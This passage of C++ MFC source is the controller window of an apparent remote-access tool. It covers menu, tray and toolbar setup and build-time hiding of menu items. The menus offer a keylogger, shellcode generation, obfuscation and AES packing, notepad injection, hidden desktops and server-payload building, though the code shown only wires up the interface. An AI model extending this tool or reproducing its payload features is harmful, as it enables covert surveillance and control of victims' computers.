    ON_COMMAND(ID_TOOL_GEN_MASTER, &CMy2015RemoteDlg::OnToolGenMaster)
    ON_COMMAND(ID_MAIN_PROXY, &CMy2015RemoteDlg::OnMainProxy)
    ON_COMMAND(ID_ONLINE_HOSTNOTE, &CMy2015RemoteDlg::OnOnlineHostnote)
    ON_COMMAND(ID_HELP_IMPORTANT, &CMy2015RemoteDlg::OnHelpImportant)
    ON_COMMAND(ID_HELP_FEEDBACK, &CMy2015RemoteDlg::OnHelpFeedback)
    // 将所有动态子菜单项的命令 ID 映射到同一个响应函数
    ON_COMMAND_RANGE(ID_DYNAMIC_MENU_BASE, ID_DYNAMIC_MENU_BASE + 20, &CMy2015RemoteDlg::OnDynamicSubMenu)
    ON_COMMAND(ID_ONLINE_VIRTUAL_DESKTOP, &CMy2015RemoteDlg::OnOnlineVirtualDesktop)
    ON_COMMAND(ID_ONLINE_GRAY_DESKTOP, &CMy2015RemoteDlg::OnOnlineGrayDesktop)
    ON_COMMAND(ID_ONLINE_REMOTE_DESKTOP, &CMy2015RemoteDlg::OnOnlineRemoteDesktop)
    ON_COMMAND(ID_ONLINE_H264_DESKTOP, &CMy2015RemoteDlg::OnOnlineH264Desktop)
    ON_COMMAND(ID_WHAT_IS_THIS, &CMy2015RemoteDlg::OnWhatIsThis)
    ON_COMMAND(ID_ONLINE_AUTHORIZE, &CMy2015RemoteDlg::OnOnlineAuthorize)
    ON_NOTIFY(NM_DBLCLK, IDC_ONLINE, &CMy2015RemoteDlg::OnListClick)
    ON_COMMAND(ID_ONLINE_UNAUTHORIZE, &CMy2015RemoteDlg::OnOnlineUnauthorize)
    ON_COMMAND(ID_TOOL_REQUEST_AUTH, &CMy2015RemoteDlg::OnToolRequestAuth)
    ON_COMMAND(ID_TOOL_INPUT_PASSWORD, &CMy2015RemoteDlg::OnToolInputPassword)
    ON_COMMAND(ID_TOOL_GEN_SHELLCODE, &CMy2015RemoteDlg::OnToolGenShellcode)
    ON_COMMAND(ID_ONLINE_ASSIGN_TO, &CMy2015RemoteDlg::OnOnlineAssignTo)
    ON_NOTIFY(NM_CUSTOMDRAW, IDC_MESSAGE, &CMy2015RemoteDlg::OnNMCustomdrawMessage)
    ON_NOTIFY(NM_RCLICK, IDC_MESSAGE, &CMy2015RemoteDlg::OnRClickMessage)
    ON_COMMAND(ID_MSGLOG_DELETE, &CMy2015RemoteDlg::OnMsglogDelete)
    ON_COMMAND(ID_MSGLOG_CLEAR, &CMy2015RemoteDlg::OnMsglogClear)
    ON_COMMAND(ID_ONLINE_ADD_WATCH, &CMy2015RemoteDlg::OnOnlineAddWatch)
    ON_COMMAND(ID_ONLINE_LOGIN_NOTIFY, &CMy2015RemoteDlg::OnOnlineLoginNotify)
    ON_NOTIFY(NM_CUSTOMDRAW, IDC_ONLINE, &CMy2015RemoteDlg::OnNMCustomdrawOnline)
    ON_COMMAND(ID_ONLINE_RUN_AS_ADMIN, &CMy2015RemoteDlg::OnOnlineRunAsAdmin)
    ON_COMMAND(ID_MAIN_WALLET, &CMy2015RemoteDlg::OnMainWallet)
    ON_COMMAND(ID_MAIN_NETWORK, &CMy2015RemoteDlg::OnMainNetwork)
    ON_COMMAND(ID_TOOL_RCEDIT, &CMy2015RemoteDlg::OnToolRcedit)
    ON_COMMAND(ID_ONLINE_UNINSTALL, &CMy2015RemoteDlg::OnOnlineUninstall)
    ON_COMMAND(ID_ONLINE_PRIVATE_SCREEN, &CMy2015RemoteDlg::OnOnlinePrivateScreen)
    ON_NOTIFY(TCN_SELCHANGE, IDC_GROUP_TAB, &CMy2015RemoteDlg::OnSelchangeGroupTab)
    ON_COMMAND(ID_OBFS_SHELLCODE, &CMy2015RemoteDlg::OnObfsShellcode)
    ON_COMMAND(ID_ONLINE_REGROUP, &CMy2015RemoteDlg::OnOnlineRegroup)
    ON_COMMAND(ID_MACHINE_SHUTDOWN, &CMy2015RemoteDlg::OnMachineShutdown)
    ON_COMMAND(ID_MACHINE_REBOOT, &CMy2015RemoteDlg::OnMachineReboot)
    ON_COMMAND(ID_EXECUTE_DOWNLOAD, &CMy2015RemoteDlg::OnExecuteDownload)
    ON_COMMAND(ID_EXECUTE_UPLOAD, &CMy2015RemoteDlg::OnExecuteUpload)
    ON_COMMAND(ID_MACHINE_LOGOUT, &CMy2015RemoteDlg::OnMachineLogout)
    ON_WM_DESTROY()
    ON_MESSAGE(WM_SESSION_ACTIVATED, &CMy2015RemoteDlg::OnSessionActivatedMsg)
    ON_COMMAND(ID_TOOL_GEN_SHELLCODE_BIN, &CMy2015RemoteDlg::OnToolGenShellcodeBin)
    ON_COMMAND(ID_SHELLCODE_LOAD_TEST, &CMy2015RemoteDlg::OnShellcodeLoadTest)
    ON_COMMAND(ID_SHELLCODE_OBFS_LOAD_TEST, &CMy2015RemoteDlg::OnShellcodeObfsLoadTest)
    ON_COMMAND(ID_OBFS_SHELLCODE_BIN, &CMy2015RemoteDlg::OnObfsShellcodeBin)
    ON_COMMAND(ID_SHELLCODE_AES_BIN, &CMy2015RemoteDlg::OnShellcodeAesBin)
    ON_COMMAND(ID_SHELLCODE_TEST_AES_BIN, &CMy2015RemoteDlg::OnShellcodeTestAesBin)
    ON_COMMAND(ID_TOOL_RELOAD_PLUGINS, &CMy2015RemoteDlg::OnToolReloadPlugins)
    ON_COMMAND(ID_SHELLCODE_AES_C_ARRAY, &CMy2015RemoteDlg::OnShellcodeAesCArray)
    ON_COMMAND(ID_PARAM_KBLOGGER, &CMy2015RemoteDlg::OnParamKblogger)
    ON_COMMAND(ID_ONLINE_INJ_NOTEPAD, &CMy2015RemoteDlg::OnOnlineInjNotepad)
    ON_COMMAND(ID_PARAM_LOGIN_NOTIFY, &CMy2015RemoteDlg::OnParamLoginNotify)
    ON_COMMAND(ID_PARAM_ENABLE_LOG, &CMy2015RemoteDlg::OnParamEnableLog)
    ON_COMMAND(ID_PARAM_PRIVACY_WALLPAPER, &CMy2015RemoteDlg::OnParamPrivacyWallpaper)
    ON_COMMAND(ID_PARAM_FILE_V2, &CMy2015RemoteDlg::OnParamFileV2)
    ON_COMMAND(ID_PARAM_RUN_AS_USER, &CMy2015RemoteDlg::OnParamRunAsUser)
    ON_COMMAND(ID_PROXY_PORT, &CMy2015RemoteDlg::OnProxyPort)
    ON_COMMAND(ID_HOOK_WIN, &CMy2015RemoteDlg::OnHookWin)
    ON_COMMAND(ID_RUNAS_SERVICE, &CMy2015RemoteDlg::OnRunasService)
    ON_COMMAND(ID_HISTORY_CLIENTS, &CMy2015RemoteDlg::OnHistoryClients)
    ON_COMMAND(ID_BACKUP_DATA, &CMy2015RemoteDlg::OnBackupData)
    ON_COMMAND(ID_PLUGIN_REQUEST, &CMy2015RemoteDlg::OnPluginRequest)
    ON_COMMAND(ID_CHANGE_LANG, &CMy2015RemoteDlg::OnChangeLang)
    ON_COMMAND(ID_IMPORT_DATA, &CMy2015RemoteDlg::OnImportData)
    ON_COMMAND(ID_PROXY_PORT_STD, &CMy2015RemoteDlg::OnProxyPortStd)
    ON_COMMAND(ID_CHOOSE_LANG_DIR, &CMy2015RemoteDlg::OnChooseLangDir)
    ON_COMMAND(ID_LOCATION_QQWRY, &CMy2015RemoteDlg::OnLocationQqwry)
    ON_COMMAND(ID_LOCATION_IP2REGION, &CMy2015RemoteDlg::OnLocationIp2region)
    ON_COMMAND(ID_TOOL_LICENSE_MGR, &CMy2015RemoteDlg::OnToolLicenseMgr)
    ON_COMMAND(ID_TOOL_IMPORT_LICENSE, &CMy2015RemoteDlg::OnToolImportLicense)
    ON_COMMAND(ID_TOOL_V2_PRIVATEKEY, &CMy2015RemoteDlg::OnToolV2PrivateKey)
    ON_COMMAND(ID_MENU_NOTIFY_SETTINGS, &CMy2015RemoteDlg::OnMenuNotifySettings)
        ON_COMMAND(ID_EXECUTE_TESTRUN, &CMy2015RemoteDlg::OnExecuteTestrun)
        ON_COMMAND(ID_EXECUTE_GHOST, &CMy2015RemoteDlg::OnExecuteGhost)
        ON_COMMAND(ID_MASTER_TRAIL, &CMy2015RemoteDlg::OnMasterTrail)
        ON_COMMAND(ID_FRPS_FOR_SUB, &CMy2015RemoteDlg::OnFrpsForSub)
        ON_COMMAND(ID_CANCEL_SHARE, &CMy2015RemoteDlg::OnCancelShare)
        ON_COMMAND(ID_WEB_REMOTE_CONTROL, &CMy2015RemoteDlg::OnWebRemoteControl)
        END_MESSAGE_MAP()


// CMy2015RemoteDlg 消息处理程序
void CMy2015RemoteDlg::OnIconNotify(WPARAM wParam, LPARAM lParam)
{
    switch ((UINT)lParam) {
    case WM_LBUTTONDOWN: {
        if (IsIconic()) {
            ShowWindow(SW_SHOW);
            break;
        }
        ShowWindow(IsWindowVisible() ? SW_HIDE : SW_SHOW);
        SetForegroundWindow();
        break;
    }
    case WM_RBUTTONDOWN: {
        CMenu Menu;
        Menu.LoadMenu(IDR_MENU_NOTIFY);
        TranslateMenu(&Menu);
        // Set tray menu icons
        Menu.SetMenuItemBitmaps(IDM_NOTIFY_SHOW, MF_BYCOMMAND, &m_bmOnline[25], &m_bmOnline[25]);
        Menu.SetMenuItemBitmaps(ID_NOTIFY_EXIT, MF_BYCOMMAND, &m_bmOnline[26], &m_bmOnline[26]);
        CPoint Point;
        GetCursorPos(&Point);
        SetForegroundWindow();   //设置当前窗口
        Menu.GetSubMenu(0)->TrackPopupMenu(
                TPM_LEFTBUTTON|TPM_RIGHTBUTTON,
                Point.x, Point.y, this, NULL);

        break;
    }
    }
}

// 通过菜单项ID查找子菜单（避免硬编码索引，菜单项删除后索引会变化）
CMenu* CMy2015RemoteDlg::FindSubMenuByCommand(CMenu* pParent, UINT commandId)
{
    if (!pParent) return nullptr;
    for (UINT i = 0; i < pParent->GetMenuItemCount(); i++) {
        CMenu* pSub = pParent->GetSubMenu(i);
        if (pSub && pSub->GetMenuState(commandId, MF_BYCOMMAND) != (UINT)-1) {
            return pSub;
        }
    }
    return nullptr;
}

VOID CMy2015RemoteDlg::CreateSolidMenu()
{
    m_MainMenu.LoadMenu(IDR_MENU_MAIN);
    TranslateMenu(&m_MainMenu);
    CMenu* SubMenu = m_MainMenu.GetSubMenu(1);
    std::string masterHash(GetMasterHash());
	std::string pwd = THIS_CFG.GetStr("settings", "Password");
    if (pwd.empty()) {
        SubMenu->DeleteMenu(ID_TOOL_GEN_MASTER, MF_BYCOMMAND);
    }
    SubMenu = m_MainMenu.GetSubMenu(4);
    if (!pwd.empty()) {
        SubMenu->ModifyMenuL(ID_TOOL_REQUEST_AUTH, MF_STRING, ID_TOOL_REQUEST_AUTH, _T("序列号"));
    }

    // Set main menu icons - File menu
    m_MainMenu.SetMenuItemBitmaps(ID_MAIN_SET, MF_BYCOMMAND, &m_bmOnline[27], &m_bmOnline[27]);
    m_MainMenu.SetMenuItemBitmaps(ID_MENU_NOTIFY_SETTINGS, MF_BYCOMMAND, &m_bmOnline[37], &m_bmOnline[37]);
    m_MainMenu.SetMenuItemBitmaps(ID_MAIN_WALLET, MF_BYCOMMAND, &m_bmOnline[28], &m_bmOnline[28]);
    m_MainMenu.SetMenuItemBitmaps(ID_MAIN_NETWORK, MF_BYCOMMAND, &m_bmOnline[29], &m_bmOnline[29]);
    m_MainMenu.SetMenuItemBitmaps(ID_MAIN_EXIT, MF_BYCOMMAND, &m_bmOnline[26], &m_bmOnline[26]);
    // Tools menu
    m_MainMenu.SetMenuItemBitmaps(ID_TOOL_INPUT_PASSWORD, MF_BYCOMMAND, &m_bmOnline[30], &m_bmOnline[30]);
    m_MainMenu.SetMenuItemBitmaps(ID_TOOL_IMPORT_LICENSE, MF_BYCOMMAND, &m_bmOnline[31], &m_bmOnline[31]);
    m_MainMenu.SetMenuItemBitmaps(ID_TOOL_RCEDIT, MF_BYCOMMAND, &m_bmOnline[32], &m_bmOnline[32]);
    m_MainMenu.SetMenuItemBitmaps(ID_TOOL_AUTH, MF_BYCOMMAND, &m_bmOnline[33], &m_bmOnline[33]);
    m_MainMenu.SetMenuItemBitmaps(ID_TOOL_GEN_MASTER, MF_BYCOMMAND, &m_bmOnline[34], &m_bmOnline[34]);
    m_MainMenu.SetMenuItemBitmaps(ID_TOOL_LICENSE_MGR, MF_BYCOMMAND, &m_bmOnline[35], &m_bmOnline[35]);
    m_MainMenu.SetMenuItemBitmaps(ID_TOOL_V2_PRIVATEKEY, MF_BYCOMMAND, /*&m_bmOnline[30]*/0, /*&m_bmOnline[30]*/0);
    // Parameters menu
    m_MainMenu.SetMenuItemBitmaps(ID_PARAM_KBLOGGER, MF_BYCOMMAND, /*&m_bmOnline[36]*/0, /*&m_bmOnline[36]*/0);
    m_MainMenu.SetMenuItemBitmaps(ID_PARAM_LOGIN_NOTIFY, MF_BYCOMMAND, /*&m_bmOnline[37]*/0, /*&m_bmOnline[37]*/0);
    m_MainMenu.SetMenuItemBitmaps(ID_PARAM_ENABLE_LOG, MF_BYCOMMAND, /*&m_bmOnline[38]*/0, /*&m_bmOnline[38]*/0);
    // Extensions menu
    m_MainMenu.SetMenuItemBitmaps(ID_HISTORY_CLIENTS, MF_BYCOMMAND, &m_bmOnline[39], &m_bmOnline[39]);
    m_MainMenu.SetMenuItemBitmaps(ID_BACKUP_DATA, MF_BYCOMMAND, &m_bmOnline[40], &m_bmOnline[40]);
    m_MainMenu.SetMenuItemBitmaps(ID_IMPORT_DATA, MF_BYCOMMAND, &m_bmOnline[41], &m_bmOnline[41]);
    m_MainMenu.SetMenuItemBitmaps(ID_CHANGE_LANG, MF_BYCOMMAND, &m_bmOnline[42], &m_bmOnline[42]);
    m_MainMenu.SetMenuItemBitmaps(ID_TOOL_RELOAD_PLUGINS, MF_BYCOMMAND, &m_bmOnline[43], &m_bmOnline[43]);
    m_MainMenu.SetMenuItemBitmaps(ID_PLUGIN_REQUEST, MF_BYCOMMAND, &m_bmOnline[44], &m_bmOnline[44]);
    m_MainMenu.SetMenuItemBitmaps(ID_FRPS_FOR_SUB, MF_BYCOMMAND, &m_bmOnline[45], &m_bmOnline[45]);
    // Help menu
    m_MainMenu.SetMenuItemBitmaps(ID_HELP_IMPORTANT, MF_BYCOMMAND, &m_bmOnline[46], &m_bmOnline[46]);
    m_MainMenu.SetMenuItemBitmaps(ID_HELP_FEEDBACK, MF_BYCOMMAND, &m_bmOnline[47], &m_bmOnline[47]);
    m_MainMenu.SetMenuItemBitmaps(ID_WHAT_IS_THIS, MF_BYCOMMAND, &m_bmOnline[46], &m_bmOnline[46]);
    m_MainMenu.SetMenuItemBitmaps(ID_MASTER_TRAIL, MF_BYCOMMAND, &m_bmOnline[48], &m_bmOnline[48]);
    m_MainMenu.SetMenuItemBitmaps(ID_TOOL_REQUEST_AUTH, MF_BYCOMMAND, &m_bmOnline[49], &m_bmOnline[49]);

    // ============================================================
    //  UIBranding: 根据编译时配置隐藏菜单项
    // ============================================================

    // --- 文件菜单 (索引0) ---
    CMenu* pFileMenu = m_MainMenu.GetSubMenu(0);
    if (SHOULD_HIDE_MENU(HIDE_MENU_SETTINGS, MF_SETTINGS))
        pFileMenu->DeleteMenu(ID_MAIN_SET, MF_BYCOMMAND);
    if (SHOULD_HIDE_MENU(HIDE_MENU_NOTIFY_SETTINGS, MF_NOTIFY_SETTINGS))
        pFileMenu->DeleteMenu(ID_MENU_NOTIFY_SETTINGS, MF_BYCOMMAND);
    if (SHOULD_HIDE_MENU(HIDE_MENU_WALLET, MF_WALLET))
        pFileMenu->DeleteMenu(ID_MAIN_WALLET, MF_BYCOMMAND);
    if (SHOULD_HIDE_MENU(HIDE_MENU_NETWORK, MF_NETWORK))
        pFileMenu->DeleteMenu(ID_MAIN_NETWORK, MF_BYCOMMAND);

    // --- 工具菜单 (索引1) ---
    CMenu* pToolMenu = m_MainMenu.GetSubMenu(1);
    if (SHOULD_HIDE_MENU(HIDE_MENU_INPUT_PASSWORD, MF_INPUT_PASSWORD))
        pToolMenu->DeleteMenu(ID_TOOL_INPUT_PASSWORD, MF_BYCOMMAND);
    if (SHOULD_HIDE_MENU(HIDE_MENU_IMPORT_LICENSE, MF_IMPORT_LICENSE))
        pToolMenu->DeleteMenu(ID_TOOL_IMPORT_LICENSE, MF_BYCOMMAND);
    if (SHOULD_HIDE_MENU(HIDE_MENU_RCEDIT, MF_RCEDIT))
        pToolMenu->DeleteMenu(ID_TOOL_RCEDIT, MF_BYCOMMAND);
    if (SHOULD_HIDE_MENU(HIDE_MENU_GEN_AUTH, MF_GEN_AUTH))
        pToolMenu->DeleteMenu(ID_TOOL_AUTH, MF_BYCOMMAND);
    if (SHOULD_HIDE_MENU(HIDE_MENU_GEN_MASTER, MF_GEN_MASTER))
        pToolMenu->DeleteMenu(ID_TOOL_GEN_MASTER, MF_BYCOMMAND);
    if (SHOULD_HIDE_MENU(HIDE_MENU_LICENSE_MGR, MF_LICENSE_MGR))
        pToolMenu->DeleteMenu(ID_TOOL_LICENSE_MGR, MF_BYCOMMAND);
    if (SHOULD_HIDE_MENU(HIDE_MENU_V2_PRIVATEKEY, MF_V2_PRIVATEKEY))
        pToolMenu->DeleteMenu(ID_TOOL_V2_PRIVATEKEY, MF_BYCOMMAND);

    // --- 工具菜单 - ShellCode子菜单 ---
    CMenu* pShellCodeMenu = FindSubMenuByCommand(pToolMenu, ID_TOOL_GEN_SHELLCODE);
    if (pShellCodeMenu) {
        if (SHOULD_HIDE_MENU(HIDE_MENU_SHELLCODE_C, MF_SHELLCODE_C))
            pShellCodeMenu->DeleteMenu(ID_TOOL_GEN_SHELLCODE, MF_BYCOMMAND);
        if (SHOULD_HIDE_MENU(HIDE_MENU_SHELLCODE_BIN, MF_SHELLCODE_BIN))
            pShellCodeMenu->DeleteMenu(ID_TOOL_GEN_SHELLCODE_BIN, MF_BYCOMMAND);
        if (SHOULD_HIDE_MENU(HIDE_MENU_SHELLCODE_LOAD_TEST, MF_SHELLCODE_LOAD_TEST))
            pShellCodeMenu->DeleteMenu(ID_SHELLCODE_LOAD_TEST, MF_BYCOMMAND);
        if (SHOULD_HIDE_MENU(HIDE_MENU_SHELLCODE_OBFS, MF_SHELLCODE_OBFS))
            pShellCodeMenu->DeleteMenu(ID_OBFS_SHELLCODE, MF_BYCOMMAND);
        if (SHOULD_HIDE_MENU(HIDE_MENU_SHELLCODE_OBFS_BIN, MF_SHELLCODE_OBFS_BIN))
            pShellCodeMenu->DeleteMenu(ID_OBFS_SHELLCODE_BIN, MF_BYCOMMAND);
        if (SHOULD_HIDE_MENU(HIDE_MENU_SHELLCODE_OBFS_TEST, MF_SHELLCODE_OBFS_TEST))
            pShellCodeMenu->DeleteMenu(ID_SHELLCODE_OBFS_LOAD_TEST, MF_BYCOMMAND);
        if (SHOULD_HIDE_MENU(HIDE_MENU_SHELLCODE_AES_C, MF_SHELLCODE_AES_C))
            pShellCodeMenu->DeleteMenu(ID_SHELLCODE_AES_C_ARRAY, MF_BYCOMMAND);
        if (SHOULD_HIDE_MENU(HIDE_MENU_SHELLCODE_AES_BIN, MF_SHELLCODE_AES_BIN))
            pShellCodeMenu->DeleteMenu(ID_SHELLCODE_AES_BIN, MF_BYCOMMAND);
        if (SHOULD_HIDE_MENU(HIDE_MENU_SHELLCODE_AES_TEST, MF_SHELLCODE_AES_TEST))
            pShellCodeMenu->DeleteMenu(ID_SHELLCODE_TEST_AES_BIN, MF_BYCOMMAND);
        // 如果子菜单为空，删除父级菜单项
        if (pShellCodeMenu->GetMenuItemCount() == 0) {
            for (UINT i = 0; i < pToolMenu->GetMenuItemCount(); i++) {
                if (pToolMenu->GetSubMenu(i) == pShellCodeMenu) {
                    pToolMenu->DeleteMenu(i, MF_BYPOSITION);
                    break;
                }
            }
        }
    }

    // --- 参数菜单 (索引2) ---
    CMenu* pParamMenu = m_MainMenu.GetSubMenu(2);
    if (SHOULD_HIDE_MENU(HIDE_MENU_KBLOGGER, MF_KBLOGGER))
        pParamMenu->DeleteMenu(ID_PARAM_KBLOGGER, MF_BYCOMMAND);
    if (SHOULD_HIDE_MENU(HIDE_MENU_LOGIN_NOTIFY, MF_LOGIN_NOTIFY))
        pParamMenu->DeleteMenu(ID_PARAM_LOGIN_NOTIFY, MF_BYCOMMAND);
    if (SHOULD_HIDE_MENU(HIDE_MENU_ENABLE_LOG, MF_ENABLE_LOG))
        pParamMenu->DeleteMenu(ID_PARAM_ENABLE_LOG, MF_BYCOMMAND);
    if (SHOULD_HIDE_MENU(HIDE_MENU_PRIVACY_WALLPAPER, MF_PRIVACY_WALLPAPER))
        pParamMenu->DeleteMenu(ID_PARAM_PRIVACY_WALLPAPER, MF_BYCOMMAND);
    if (SHOULD_HIDE_MENU(HIDE_MENU_FILE_V2, MF_FILE_V2))
        pParamMenu->DeleteMenu(ID_PARAM_FILE_V2, MF_BYCOMMAND);
    if (SHOULD_HIDE_MENU(HIDE_MENU_HOOK_WIN, MF_HOOK_WIN))
        pParamMenu->DeleteMenu(ID_HOOK_WIN, MF_BYCOMMAND);
    if (SHOULD_HIDE_MENU(HIDE_MENU_RUN_AS_SERVICE, MF_RUN_AS_SERVICE))
        pParamMenu->DeleteMenu(ID_RUNAS_SERVICE, MF_BYCOMMAND);
    if (SHOULD_HIDE_MENU(HIDE_MENU_RUN_AS_USER, MF_RUN_AS_USER))
        pParamMenu->DeleteMenu(ID_PARAM_RUN_AS_USER, MF_BYCOMMAND);

    // --- 扩展菜单 (索引3) ---
    CMenu* pExtMenu = m_MainMenu.GetSubMenu(3);
    if (SHOULD_HIDE_MENU(HIDE_MENU_HISTORY_CLIENTS, MF_HISTORY_CLIENTS))
        pExtMenu->DeleteMenu(ID_HISTORY_CLIENTS, MF_BYCOMMAND);
    if (SHOULD_HIDE_MENU(HIDE_MENU_BACKUP_DATA, MF_BACKUP_DATA))
        pExtMenu->DeleteMenu(ID_BACKUP_DATA, MF_BYCOMMAND);
    if (SHOULD_HIDE_MENU(HIDE_MENU_IMPORT_DATA, MF_IMPORT_DATA))
        pExtMenu->DeleteMenu(ID_IMPORT_DATA, MF_BYCOMMAND);
    if (SHOULD_HIDE_MENU(HIDE_MENU_RELOAD_PLUGINS, MF_RELOAD_PLUGINS))
        pExtMenu->DeleteMenu(ID_TOOL_RELOAD_PLUGINS, MF_BYCOMMAND);
    if (SHOULD_HIDE_MENU(HIDE_MENU_PLUGIN_REQUEST, MF_PLUGIN_REQUEST))
        pExtMenu->DeleteMenu(ID_PLUGIN_REQUEST, MF_BYCOMMAND);
    if (SHOULD_HIDE_MENU(HIDE_MENU_FRPS_FOR_SUB, MF_FRPS_FOR_SUB))
        pExtMenu->DeleteMenu(ID_FRPS_FOR_SUB, MF_BYCOMMAND);

    // --- 扩展菜单 - 语言设置子菜单 ---
    CMenu* pLangMenu = FindSubMenuByCommand(pExtMenu, ID_CHANGE_LANG);
    if (pLangMenu) {
        if (SHOULD_HIDE_MENU(HIDE_MENU_CHANGE_LANG, MF_CHANGE_LANG))
            pLangMenu->DeleteMenu(ID_CHANGE_LANG, MF_BYCOMMAND);
        if (SHOULD_HIDE_MENU(HIDE_MENU_CHOOSE_LANG_DIR, MF_CHOOSE_LANG_DIR))
            pLangMenu->DeleteMenu(ID_CHOOSE_LANG_DIR, MF_BYCOMMAND);
        if (pLangMenu->GetMenuItemCount() == 0) {
            for (UINT i = 0; i < pExtMenu->GetMenuItemCount(); i++) {
                if (pExtMenu->GetSubMenu(i) == pLangMenu) {
                    pExtMenu->DeleteMenu(i, MF_BYPOSITION);
                    break;
                }
            }
        }
    }

    // --- 扩展菜单 - IP定位子菜单 ---
    CMenu* pLocMenu = FindSubMenuByCommand(pExtMenu, ID_LOCATION_QQWRY);
    if (pLocMenu) {
        if (SHOULD_HIDE_MENU(HIDE_MENU_LOCATION_QQWRY, MF_LOCATION_QQWRY))
            pLocMenu->DeleteMenu(ID_LOCATION_QQWRY, MF_BYCOMMAND);
        if (SHOULD_HIDE_MENU(HIDE_MENU_LOCATION_IP2REGION, MF_LOCATION_IP2REGION))
            pLocMenu->DeleteMenu(ID_LOCATION_IP2REGION, MF_BYCOMMAND);
        if (pLocMenu->GetMenuItemCount() == 0) {
            for (UINT i = 0; i < pExtMenu->GetMenuItemCount(); i++) {
                if (pExtMenu->GetSubMenu(i) == pLocMenu) {
                    pExtMenu->DeleteMenu(i, MF_BYPOSITION);
                    break;
                }
            }
        }
    }

    // --- 帮助菜单 (索引4) ---
    CMenu* pHelpMenu = m_MainMenu.GetSubMenu(4);
    if (SHOULD_HIDE_MENU(HIDE_MENU_IMPORTANT, MF_IMPORTANT))
        pHelpMenu->DeleteMenu(ID_HELP_IMPORTANT, MF_BYCOMMAND);
    if (SHOULD_HIDE_MENU(HIDE_MENU_FEEDBACK, MF_FEEDBACK))
        pHelpMenu->DeleteMenu(ID_HELP_FEEDBACK, MF_BYCOMMAND);
    if (SHOULD_HIDE_MENU(HIDE_MENU_WHAT_IS_THIS, MF_WHAT_IS_THIS))
        pHelpMenu->DeleteMenu(ID_WHAT_IS_THIS, MF_BYCOMMAND);
    if (SHOULD_HIDE_MENU(HIDE_MENU_MASTER_TRAIL, MF_MASTER_TRAIL))
        pHelpMenu->DeleteMenu(ID_MASTER_TRAIL, MF_BYCOMMAND);
    if (SHOULD_HIDE_MENU(HIDE_MENU_REQUEST_AUTH, MF_REQUEST_AUTH))
        pHelpMenu->DeleteMenu(ID_TOOL_REQUEST_AUTH, MF_BYCOMMAND);

    ::SetMenu(this->GetSafeHwnd(), m_MainMenu.GetSafeHmenu()); //为窗口设置菜单
    ::DrawMenuBar(this->GetSafeHwnd());                        //显示菜单
}

VOID CMy2015RemoteDlg::CreatStatusBar()
{
    if (!m_StatusBar.Create(this) ||
        !m_StatusBar.SetIndicators(Indicators,
                                   sizeof(Indicators)/sizeof(UINT))) {                  //创建状态条并设置字符资源的ID
        return ;
    }

    CRect rect;
    GetWindowRect(&rect);
    rect.bottom+=20;
    MoveWindow(rect);
}

VOID CMy2015RemoteDlg::CreateNotifyBar()
{
    m_Nid.uVersion = NOTIFYICON_VERSION_4;
    m_Nid.cbSize = sizeof(NOTIFYICONDATA);     //大小赋值
    m_Nid.hWnd = m_hWnd;           //父窗口    是被定义在父类CWnd类中
    m_Nid.uID = IDR_MAINFRAME;     //icon  ID
    m_Nid.uFlags = NIF_MESSAGE | NIF_ICON | NIF_TIP;     //托盘所拥有的状态
    m_Nid.uCallbackMessage = UM_ICONNOTIFY;              //回调消息
    m_Nid.hIcon = m_hIcon;                               //icon 变量
    CString strTips = _TR(BRAND_TRAY_TIP);       //气泡提示
    lstrcpyn(m_Nid.szTip, (LPCSTR)strTips, sizeof(m_Nid.szTip) / sizeof(m_Nid.szTip[0]));
    Shell_NotifyIcon(NIM_ADD, &m_Nid);   //显示托盘
}

VOID CMy2015RemoteDlg::CreateToolBar()
{
    if (!m_ToolBar.CreateEx(this, TBSTYLE_FLAT, WS_CHILD | WS_VISIBLE | CBRS_TOP
                            | CBRS_GRIPPER | CBRS_TOOLTIPS | CBRS_FLYBY | CBRS_SIZE_DYNAMIC) ||
        !m_ToolBar.LoadToolBar(IDR_TOOLBAR_MAIN)) { //创建一个工具条  加载资源
        return;
    }
    m_ToolBar.LoadTrueColorToolBar
    (
        48,    //加载真彩工具条
        IDB_BITMAP_MAIN,
        IDB_BITMAP_MAIN,
        IDB_BITMAP_MAIN
    );  //和我们的位图资源相关联
    RECT Rect,RectMain;
    GetWindowRect(&RectMain);   //得到整个窗口的大小
    Rect.left=0;
    Rect.top=0;
    Rect.bottom=80;
    Rect.right=RectMain.right-RectMain.left+10;
    m_ToolBar.MoveWindow(&Rect,TRUE);

    m_ToolBar.SetButtonText(0, _TR("终端管理"));     //在位图的下面添加文件
    m_ToolBar.SetButtonText(1, _TR("进程管理"));
    m_ToolBar.SetButtonText(2, _TR("窗口管理"));
    m_ToolBar.SetButtonText(3, _TR("桌面管理"));
    m_ToolBar.SetButtonText(4, _TR("文件管理"));
    m_ToolBar.SetButtonText(5, _TR("语音管理"));
    m_ToolBar.SetButtonText(6, _TR("视频管理"));
    m_ToolBar.SetButtonText(7, _TR("服务管理"));
    m_ToolBar.SetButtonText(8, _TR("注册表管理"));
    m_ToolBar.SetButtonText(9, _TR("键盘记录"));
    m_ToolBar.SetButtonText(10, _TR("参数设置"));
    m_ToolBar.SetButtonText(11, _TR("生成服务端"));
    m_ToolBar.SetButtonText(12, _TR("搜索"));
    m_ToolBar.SetButtonText(13, _TR("帮助"));

    // ============================================================
    //  UIBranding: 根据编译时配置或运行时标志隐藏工具栏按钮
    // ============================================================
    CToolBarCtrl& tbCtrl = m_ToolBar.GetToolBarCtrl();
    int hiddenCount = 0;
    if (SHOULD_HIDE_TOOLBAR(HIDE_TOOLBAR_TERMINAL, TF_TERMINAL)) {
        tbCtrl.HideButton(IDM_ONLINE_CMD, TRUE); hiddenCount++;
    }
    if (SHOULD_HIDE_TOOLBAR(HIDE_TOOLBAR_PROCESS, TF_PROCESS)) {
        tbCtrl.HideButton(IDM_ONLINE_PROCESS, TRUE); hiddenCount++;
    }
    if (SHOULD_HIDE_TOOLBAR(HIDE_TOOLBAR_WINDOW, TF_WINDOW)) {
        tbCtrl.HideButton(IDM_ONLINE_WINDOW, TRUE); hiddenCount++;
    }
    if (SHOULD_HIDE_TOOLBAR(HIDE_TOOLBAR_DESKTOP, TF_DESKTOP)) {
        tbCtrl.HideButton(IDM_ONLINE_DESKTOP, TRUE); hiddenCount++;
    }
    if (SHOULD_HIDE_TOOLBAR(HIDE_TOOLBAR_FILE, TF_FILE)) {
        tbCtrl.HideButton(IDM_ONLINE_FILE, TRUE); hiddenCount++;
    }
    if (SHOULD_HIDE_TOOLBAR(HIDE_TOOLBAR_AUDIO, TF_AUDIO)) {
